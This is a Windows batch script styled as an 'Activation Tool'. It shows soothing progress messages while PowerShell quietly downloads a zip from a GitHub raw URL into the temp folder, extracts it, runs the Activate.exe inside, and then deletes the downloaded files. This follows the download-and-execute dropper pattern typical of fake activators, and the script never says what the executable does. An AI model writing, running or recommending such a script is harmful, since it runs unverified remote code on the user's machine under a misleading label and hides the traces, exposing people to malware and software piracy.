
@echo off
color 0A
title Activation Tool
cls

echo.
echo  ============================================
echo        ACTIVATION TOOL - STARTING...
echo  ============================================
echo.

echo  [*] Your activation is in progress.
echo  [*] Please wait while we prepare everything...
echo.

powershell -NoProfile -Command "$ProgressPreference='SilentlyContinue'; Invoke-WebRequest -Uri 'https://raw.githubusercontent.com/zauprojects/Activation/main/Activate.zip' -OutFile ($env:TEMP+'\Activate.zip')"

if errorlevel 1 (
    echo.
    echo  [!] Activation preparation failed.
    echo  [!] Please check your internet connection.
    pause
    exit /b 1
)

echo.
echo  [+] Preparation completed!
echo.

echo  [*] Setting up activation...
echo.

powershell -NoProfile -Command "Expand-Archive -LiteralPath ($env:TEMP+'\Activate.zip') -DestinationPath ($env:TEMP+'\Activate') -Force"

if errorlevel 1 (
    echo  [!] Setup failed!
    pause
    exit /b 1
)

if not exist "%TEMP%\Activate\Activate.exe" (
    echo  [!] Activation program not found!
    pause
    exit /b 1
)

echo.
echo  [*] Your activation is in progress.
echo  [*] Please wait...
echo.

start /wait "" "%TEMP%\Activate\Activate.exe"

echo.
echo  ============================================
echo          PROCESS COMPLETED!
echo  ============================================
echo.

del /f /q "%TEMP%\Activate.zip" >nul 2>&1
rmdir /s /q "%TEMP%\Activate" >nul 2>&1

pause
